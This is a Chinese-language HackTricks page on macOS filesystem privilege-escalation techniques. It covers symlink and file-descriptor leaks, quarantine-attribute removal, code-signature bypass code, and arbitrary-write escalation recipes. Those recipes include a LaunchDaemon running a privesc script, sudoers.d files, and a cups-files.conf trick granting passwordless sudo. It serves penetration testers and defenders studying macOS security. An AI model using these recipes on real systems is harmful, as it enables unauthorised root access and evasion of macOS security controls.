# <span class="translation-source-anchor" id="macos-fs-tricks"></span>macOS 文件系统技巧

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="posix-permissions-combinations"></span>POSIX 权限组合

对于**目录**，三个权限位的含义与普通文件不同。`chmod(1)` 将应用于目录的执行位称为“**搜索**”：<sup>[[2]](#references)</sup>

> `0100` 对于文件，允许所有者执行。对于目录，允许所有者在目录中**搜索**。

- **读取** - 可以**枚举**目录项（列出名称）。
- **写入** - 可以在目录中**创建、重命名和删除目录项**。请注意，这是*包含该文件的*目录的属性，而不是文件本身：只要可以写入文件的父目录，即使无法读取或写入该文件，也可以将其删除。
  - 要删除**子目录**，它必须为空；而要做到这一点，就需要有足够的权限删除其中的所有内容。
  - 如果目录设置了**粘滞位**（`S_ISVTX`，例如 `/tmp`），则会受到限制——POSIX 规定，此时进程只有在拥有该文件、拥有该目录或具有适当权限的情况下，才能删除或重命名其中的文件。<sup>[[1]](#references)</sup>
- **执行 / 搜索** - 允许你**遍历**该目录。路径名解析会在“前一个组件指定的目录中”查找每个组件，因此，**只要路径前缀中的任意一个组件失去搜索权限，其下的所有内容便都无法通过路径访问**， 即使叶文件本身对所有用户都可读。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="dangerous-combinations"></span>危险组合

**如何覆盖由 root 拥有的文件/文件夹**，但：

- 路径中的一个父**目录所有者**是该用户
- 路径中的一个父**目录所有者**是具有**写入权限**的**用户组**
- 某个用户**组**对**文件**具有**写入**权限

利用上述任一组合，攻击者都可以在预期路径中**注入**一个**符号链接/硬链接**，从而获得特权任意写入能力。

### <span class="translation-source-anchor" id="folder-root-rx-special-case"></span>文件夹 root R+X 特例

这直接源自上面的路径名解析规则。如果一个**目录只向 root 授予 R+X 权限**，那么其他人就无法*通过路径*访问其中的文件——但**文件自身的权限位仍可能允许宽松访问**。唯一的阻碍就是该目录。

因此，任何能让文件**离开该目录**的手段——例如特权进程将攻击者选择的路径**移动/重命名/复制**到一个你*可以*遍历的位置——都会导致任意读取，而无需突破文件自身的权限模式：

```bash
# Reproduce the primitive locally
sudo mkdir -p /tmp/locked && sudo chmod 700 /tmp/locked
sudo sh -c 'echo secret > /tmp/locked/data.txt; chmod 644 /tmp/locked/data.txt'

ls -l /tmp/locked/data.txt   # Permission denied: cannot even stat through the directory
cat /tmp/locked/data.txt     # Permission denied

# The file itself is mode 644 - only the parent directory's search bit blocks you.
sudo ls -l /tmp/locked/
```

留意特权文件搬运程序（安装程序、日志轮转工具、崩溃/诊断信息收集器、备份和“导出”功能），它们会接受低权限用户提供的源路径。

## <span class="translation-source-anchor" id="symbolic-link--hard-link"></span>符号链接 / 硬链接

### <span class="translation-source-anchor" id="permissive-filefolder"></span>权限宽松的文件/文件夹

如果特权进程正在向一个**文件**写入数据，而该文件可能由**低权限用户** **控制**，或可能是由低权限用户**预先创建**的。用户只需通过符号链接或硬链接将其**指向另一个文件**，特权进程就会写入该文件。

检查其他章节，看看攻击者是否能**滥用任意写入来提升权限**。

### <span class="translation-source-anchor" id="open-o_nofollow"></span>打开 `O_NOFOLLOW`

根据 [`open(2)`](https://keith.github.io/xcode-man-pages/open.2.html)：*“如果掩码中使用了 `O_NOFOLLOW`，且传递给 `open()` 的目标文件是符号链接，那么 `open()` 将失败。”* 只检查**最终**路径组件—— 每个**中间**路径组件仍会被解析并跟随。因此，即使开发者用 `O_NOFOLLOW`“保护”写入，攻击者仍可在目标路径的任一**父目录**中放置符号链接发动攻击。<sup>[[3]](#references)</sup>

同一手册页还记录了真正能弥补这一漏洞的标志：<sup>[[3]](#references)</sup>

- **`O_NOFOLLOW_ANY`** — *“如果……传递给 `open()` 的路径中的任何组件是符号链接，那么 `open()` 将失败。”*
- **`O_RESOLVE_BENEATH`** — *“如果……指定的路径解析结果逃逸出与该 fd 关联的目录，那么 `openat()` 将失败。”*

此外，还可以相对于已验证的目录 FD 调用 `openat()`，或使用 `realpath()` 后重新验证；这是阻止路径中途发生符号链接替换的剩余方法。

## .fileloc

扩展名为 **`.fileloc`** 的文件可以指向其他应用程序或二进制文件，因此打开它们时，指向的应用程序/二进制文件就会被执行。\
示例：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>URL</key>
    <string>file:///System/Applications/Calculator.app</string>
    <key>URLPrefix</key>
    <integer>0</integer>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="file-descriptors"></span>文件描述符

### <span class="translation-source-anchor" id="leak-fd-no-o_cloexec"></span>泄漏 FD（未设置 `O_CLOEXEC`）

如果调用 `open` 时没有设置 `O_CLOEXEC` 标志，文件描述符就会由子进程继承。因此，如果特权进程打开一个特权文件，并执行攻击者控制的进程，攻击者就会**继承指向该特权文件的 FD**。

典型案例是 **OS X 10.10 中的 `DYLD_PRINT_TO_FILE` 本地权限提升漏洞**（[SektionEins](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html)）：<sup>[[4]](#references)</sup>

- 即使在**受限（suid root）二进制文件**中，`dyld` 也会处理 `DYLD_PRINT_TO_FILE=/path`，因为该变量是在 `processDyldEnvironmentVariable()` 之外解析的。
- 它执行了 `open(loggingPath, O_WRONLY | O_CREAT | O_APPEND, 0644)`，因此**在任意路径创建了一个 root 所有的文件**。
- 这个 FD**从未关闭，也没有设置执行时关闭标志**，因此 suid 二进制文件的每个子进程都会继承一个**可写入 root 所有文件的 FD**。
- 例如，运行 `DYLD_PRINT_TO_FILE=/etc/target suid_binary`，然后在子进程中读取继承的 FD 编号，就能任意写入 root 所有的文件；`fcntl(fd, F_SETFL, 0)` 甚至能清除 `O_APPEND`，从而允许覆盖而非追加。

每当特权进程在打开文件后、**先** `exec` 运行某个你控制的程序时，都会出现同样的情况（辅助工具、通过 `$EDITOR` 调用的 `crontab` 式编辑器、从环境变量指定的路径打开的日志/调试文件等……）。用以下命令枚举继承的 FD：

```bash
# From inside the child process
ls -l /dev/fd/
# or
lsof -p $$
```

任何大于 `2`、且指向你自己无法打开的文件的 FD，都可用作任意写入（或任意读取）原语。

## <span class="translation-source-anchor" id="avoid-quarantine-xattrs-tricks"></span>避免使用隔离属性扩展（quarantine xattrs）技巧

### <span class="translation-source-anchor" id="remove-it"></span>移除它

```bash
xattr -d com.apple.quarantine /path/to/file_or_app
```

### <span class="translation-source-anchor" id="uchg--uchange--uimmutable-flag"></span>uchg / uchange / uimmutable 标志

如果文件/文件夹具有此不可变属性，就无法为其设置 xattr

```bash
echo asd > /tmp/asd
chflags uchg /tmp/asd # "chflags uchange /tmp/asd" or "chflags uimmutable /tmp/asd"
xattr -w com.apple.quarantine "" /tmp/asd
xattr: [Errno 1] Operation not permitted: '/tmp/asd'

ls -lO /tmp/asd
# check the "uchg" in the output
```

### <span class="translation-source-anchor" id="file-systems-without-xattr-support"></span>不支持 xattr 的文件系统

macOS 可以挂载的文件系统，并非都能原生存储**扩展属性**。HFS+ 和 APFS 支持；**FAT32、exFAT 和（大多数）NFS 挂载则不支持**—— macOS 会通过写入名为 `._<filename>` 的 **AppleDouble** 旁置文件来模拟这些属性（[The Eclectic Light Company](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)）。<sup>[[5]](#references)</sup>

这对隔离属性很重要，因为只有在 xattr 确实能够写入**并从同一卷读回**时，它才会保留下来：

```bash
# Check whether a mount point round-trips xattrs at all
xattr -w com.apple.quarantine "0081;00000000;test;" /Volumes/SOMEUSB/file
xattr -p com.apple.quarantine /Volumes/SOMEUSB/file
ls -a /Volumes/SOMEUSB/          # look for the ._file AppleDouble companion
```

如果之后通过会忽略 `._` 配套文件的路径读取该卷（或者配套文件被移除/删除），文件到达时就**没有隔离标记**——而未隔离的 `.app` 就足以逃逸 App Sandbox， 详情参见[macOS Sandbox Debug & Bypass](../macos-sandbox/macos-sandbox-debug-and-bypass/README.md#bypassing-quarantine-attribute)。

### <span class="translation-source-anchor" id="writeextattr-acl-and-appledouble-quarantine-behavior"></span>writeextattr ACL 与 AppleDouble 隔离行为

关于 `writeextattr` ACL 示例、`com.apple.acl.text` AppleDouble 机制，以及旁置文件的构造和验证步骤，请参见[AppleDouble/ACL 隔离绕过复现](macos-appledouble-acl-quarantine-bypass.md)。

## <span class="translation-source-anchor" id="bypass-signature-checks"></span>绕过签名检查

### <span class="translation-source-anchor" id="bypass-platform-binaries-checks"></span>绕过平台二进制文件检查

某些安全检查会检查二进制文件是否为**平台二进制文件**，例如以此决定是否允许连接 XPC 服务。不过，正如在 https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/ 中所展示的，可以通过获取一个平台二进制文件（例如 /bin/ls），并使用环境变量借助 dyld 注入漏洞利用代码来绕过此检查：变量 `DYLD_INSERT_LIBRARIES`。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="bypass-flags-cs_require_lv-and-cs_forced_lv"></span>绕过标志 `CS_REQUIRE_LV` 和 `CS_FORCED_LV`

正在执行的二进制文件可以修改自身标志，以通过如下代码绕过检查：<sup>[[7]](#references)</sup>

```c
// Code from https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/
int pid = getpid();
NSString *exePath = NSProcessInfo.processInfo.arguments[0];

uint32_t status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
status |= 0x2000; // CS_REQUIRE_LV
csops(pid, 9, &status, 4); // CS_OPS_SET_STATUS

status = SecTaskGetCodeSignStatus(SecTaskCreateFromSelf(0));
NSLog(@"=====Inject successfully into %d(%@), csflags=0x%x", pid, exePath, status);
```



## <span class="translation-source-anchor" id="bypass-code-signatures"></span>绕过代码签名

Bundle 中包含文件 **`_CodeSignature/CodeResources`**，其中包含 Bundle 中每个**文件**的**哈希值**，并涵盖整个**Bundle**。请注意，CodeResources 的哈希值也**嵌入在可执行文件中**，所以我们也不能篡改它。

不过，有些文件不会检查其签名；这些文件在 plist 中的键 omit 下列出，例如：

```xml
<dict>
...
	<key>rules</key>
	<dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
	</dict>
	<key>rules2</key>
...
		<key>^(.*/index.html)?\.DS_Store$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>2000</real>
		</dict>
...
		<key>^PkgInfo$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>20</real>
		</dict>
...
		<key>^Resources/.*\.lproj/locversion.plist$</key>
		<dict>
			<key>omit</key>
			<true/>
			<key>weight</key>
			<real>1100</real>
		</dict>
...
</dict>
```

可以使用命令行计算资源的签名：

```bash
openssl dgst -binary -sha1 /System/Cryptexes/App/System/Applications/Safari.app/Contents/Resources/AppIcon.icns | openssl base64
```

## <span class="translation-source-anchor" id="mount-dmgs"></span>挂载 dmg

用户可以挂载自定义 dmg，甚至可以覆盖某些现有文件夹。以下是创建包含自定义内容的自定义 dmg 包的方法：

```bash
# Create the volume
hdiutil create /private/tmp/tmp.dmg -size 2m -ov -volname CustomVolName -fs APFS 1>/dev/null
mkdir /private/tmp/mnt

# Mount it
hdiutil attach -mountpoint /private/tmp/mnt /private/tmp/tmp.dmg 1>/dev/null

# Add custom content to the volume
mkdir /private/tmp/mnt/custom_folder
echo "hello" > /private/tmp/mnt/custom_folder/custom_file

# Detach it
hdiutil detach /private/tmp/mnt 1>/dev/null

# Next time you mount it, it will have the custom content you wrote

# You can also create a dmg from an app using:
hdiutil create -srcfolder justsome.app justsome.dmg
```

通常，macOS 会通过与 `com.apple.DiskArbitrarion.diskarbitrariond` Mach 服务（由 `/usr/libexec/diskarbitrationd` 提供）通信来挂载磁盘。如果在 LaunchDaemons plist 文件中添加参数 `-d` 并重启，它就会将日志存储在 `/var/log/diskarbitrationd.log` 中。\
不过，也可以使用 `hdik` 和 `hdiutil` 等工具直接与 `com.apple.driver.DiskImages` kext 通信。

## <span class="translation-source-anchor" id="arbitrary-writes"></span>任意写入

### <span class="translation-source-anchor" id="periodic-sh-scripts"></span>定期执行的 shell 脚本

如果你的脚本可以被解释为**shell 脚本**，就可以覆盖 **`/etc/periodic/daily/999.local`** shell 脚本，它每天都会被触发。

你可以通过以下命令**伪造**该脚本的执行：**`sudo periodic daily`**

### <span class="translation-source-anchor" id="daemons"></span>守护进程

编写一个任意的 **LaunchDaemon**，例如 **`/Library/LaunchDaemons/xyz.hacktricks.privesc.plist`**，并在 plist 中配置为执行任意脚本，例如：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
    <dict>
        <key>Label</key>
        <string>com.sample.Load</string>
        <key>ProgramArguments</key>
        <array>
            <string>/Applications/Scripts/privesc.sh</string>
        </array>
        <key>RunAtLoad</key>
        <true/>
    </dict>
</plist>
```

只需生成脚本 `/Applications/Scripts/privesc.sh`，其中包含你希望以 root 身份运行的**命令**。

### <span class="translation-source-anchor" id="sudoers-file"></span>Sudoers 文件

如果你拥有**任意写入**权限，就可以在 **`/etc/sudoers.d/`** 文件夹中创建文件，授予自己 **sudo** 权限。

### <span class="translation-source-anchor" id="path-files"></span>PATH 文件

文件 **`/etc/paths`** 是填充 PATH 环境变量的主要位置之一。你必须拥有 root 权限才能覆盖该文件；但如果**特权进程**中的脚本正在执行某个**未使用完整路径的命令**，你或许可以通过修改此文件来**劫持**该命令。

你也可以在 **`/etc/paths.d`** 中写入文件，将新目录加载到 `PATH` 环境变量中。

### cups-files.conf

[这篇 writeup](https://www.kandji.io/blog/macos-audit-story-part1) 中使用了这一技术。<sup>[[8]](#references)</sup>

创建文件 `/etc/cups/cups-files.conf`，并写入以下内容：

```
ErrorLog /etc/sudoers.d/lpe
LogFilePerm 777
<some junk>
```

这将创建文件 `/etc/sudoers.d/lpe`，权限为 777。末尾多余的内容是为了触发错误日志的创建。

然后，在 `/etc/sudoers.d/lpe` 中写入所需的提权配置，例如 `%staff ALL=(ALL) NOPASSWD:ALL`。

接着，再次修改文件 `/etc/cups/cups-files.conf`，将其设置为 `LogFilePerm 700`，然后调用 `cupsctl`，使新的 sudoers 文件生效。

### <span class="translation-source-anchor" id="sandbox-escape"></span>逃逸沙箱

通过对文件系统进行任意写入，有可能逃逸 macOS 沙箱。一些示例请参阅 [macOS 自动启动](../../../../macos-auto-start-locations.md)页面；一种常见方法是在 `~/Library/Preferences/com.apple.Terminal.plist` 中写入 Terminal 偏好设置文件，使其在启动时执行命令，然后通过 `open` 调用它。

## <span class="translation-source-anchor" id="generate-writable-files-as-other-users"></span>以其他用户身份生成可写文件

一种非常常见的提权原语是让**特权进程替你创建文件**，并且该文件位于你控制的目录中，然后保留对该文件的**写入权限**。这需要两个条件：

1. 你拥有的目录（或你可以在其中设置**可继承 ACL**的目录），这样在其中创建的任何内容都会继承你的权限。
2. 一个特权/`suid`进程，可以告知它应在**何处**创建文件——通常通过调试/日志环境变量、配置文件或辅助程序的 XPC API 实现。

**可继承 ACL**这一点能让你写入所创建的文件，即便文件归其他用户所有。[`chmod(1)`](https://keith.github.io/xcode-man-pages/chmod.1.html) 中记录了 `file_inherit` / `directory_inherit` 继承标志：<sup>[[2]](#references)</sup>

```bash
DIRNAME=/tmp/inherit_test
mkdir -p "$DIRNAME"

# file_inherit + directory_inherit => everything created inside is writable by me
chmod +a "$(whoami) allow read,write,append,execute,readattr,writeattr,readextattr,writeextattr,chown,delete,writesecurity,readsecurity,list,search,add_file,add_subdirectory,delete_child,file_inherit,directory_inherit" "$DIRNAME"

ls -lde "$DIRNAME"   # confirm the ACE is present
```

现在，特权进程在 `$DIRNAME` 中创建的任何文件都**可由你写入**。如果该目录还是之后会被**以 root 身份执行**的位置（`/etc/periodic/*`、`/etc/cron.d`、`/etc/sudoers.d`、LaunchDaemon 目录等），这就能直接提权至 root。要了解获得文件后该写入什么，请参阅上文的 [Sudoers File](#sudoers-file) 和 [cups-files.conf](#cups-filesconf) 部分。

有关“环境变量让 root 进程创建文件，且 FD 泄漏给你”这一完整实例，请参阅上文的 [Leak FD (no `O_CLOEXEC`)](#leak-fd-no-o_cloexec)。

## <span class="translation-source-anchor" id="posix-shared-memory"></span>POSIX 共享内存

**POSIX 共享内存**让符合 POSIX 标准的操作系统中的进程能够访问同一块内存区域；与其他进程间通信方式相比，它能实现更快的通信。其过程包括使用 `shm_open()` 创建或打开共享内存对象，使用 `ftruncate()` 设置其大小，并通过 `mmap()` 将其映射到进程的地址空间。随后，进程可以直接读取和写入这块内存区域。为管理并发访问并防止数据损坏，通常会使用互斥锁或信号量等同步机制。最后，进程使用 `munmap()` 和 `close()` 解除映射并关闭共享内存，也可以选择使用 `shm_unlink()` 移除内存对象。这种机制尤其适用于多个进程需要快速访问共享数据的环境，可实现高效、快速的进程间通信。

<details>

<summary>生产者代码示例</summary>

```c
// gcc producer.c -o producer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Create the shared memory object
    int shm_fd = shm_open(name, O_CREAT | O_RDWR, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Configure the size of the shared memory object
    if (ftruncate(shm_fd, SIZE) == -1) {
        perror("ftruncate");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ | PROT_WRITE, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Write to the shared memory
    sprintf(ptr, "Hello from Producer!");

    // Unmap and close, but do not unlink
    munmap(ptr, SIZE);
    close(shm_fd);

    return 0;
}
```

</details>

<details>

<summary>消费者代码示例</summary>

```c
// gcc consumer.c -o consumer -lrt
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>

int main() {
    const char *name = "/my_shared_memory";
    const int SIZE = 4096; // Size of the shared memory object

    // Open the shared memory object
    int shm_fd = shm_open(name, O_RDONLY, 0666);
    if (shm_fd == -1) {
        perror("shm_open");
        return EXIT_FAILURE;
    }

    // Memory map the shared memory
    void *ptr = mmap(0, SIZE, PROT_READ, MAP_SHARED, shm_fd, 0);
    if (ptr == MAP_FAILED) {
        perror("mmap");
        return EXIT_FAILURE;
    }

    // Read from the shared memory
    printf("Consumer received: %s\n", (char *)ptr);

    // Cleanup
    munmap(ptr, SIZE);
    close(shm_fd);
    shm_unlink(name); // Optionally unlink

    return 0;
}

```

</details>

## <span class="translation-source-anchor" id="macos-guarded-descriptors"></span>macOS 受保护描述符

**macOS 受保护描述符**是 macOS 引入的一项安全功能，用于增强用户应用中**文件描述符操作**的安全性和可靠性。这些受保护描述符可以为文件描述符关联特定限制或“保护”，并由内核强制执行。

此功能对于防止某些类型的安全漏洞特别有用，例如**未经授权的文件访问**或**竞态条件**。例如，当一个线程访问文件描述符时，可能会使**另一个易受攻击的线程也能访问该描述符**；或者文件描述符被易受攻击的子进程**继承**，这些情况都会导致漏洞。与此功能相关的一些函数包括：

- `guarded_open_np`：打开带有保护的文件描述符
- `guarded_close_np`：关闭它
- `change_fdguard_np`：更改文件描述符上的保护标志（甚至移除保护）

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [POSIX.1-2024 — 基础定义，第 4 章（文件访问权限、目录保护、路径名解析）](https://pubs.opengroup.org/onlinepubs/9799919799/basedefs/V1_chap04.html)
- [2] [`chmod(1)` 手册页](https://keith.github.io/xcode-man-pages/chmod.1.html)（目录搜索/执行位、ACL 继承标志）
- [3] [`open(2)` 手册页](https://keith.github.io/xcode-man-pages/open.2.html)（`O_NOFOLLOW`、`O_NOFOLLOW_ANY`、`O_RESOLVE_BENEATH`）
- [4] [SektionEins - OS X 10.10 DYLD_PRINT_TO_FILE 本地权限提升](https://www.sektioneins.de/en/blog/15-07-07-dyld_print_to_file_lpe.html)（未设置执行时关闭标志的泄漏文件描述符）
- [5] [The Eclectic Light Company - 哪些文件系统和云服务会保留扩展属性？](https://eclecticlight.co/2018/01/12/which-file-systems-and-cloud-services-preserve-extended-attributes/)
- [7] [Mickey (Jhftss) - macOS 沙盒逃逸的新时代](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [8] [Kandji - 揭示 Apple 漏洞：diskarbitrationd 和 storagekitd 审计故事（第一部分）](https://www.kandji.io/blog/macos-audit-story-part1)

{{#include ../../../../banners/hacktricks-training.md}}
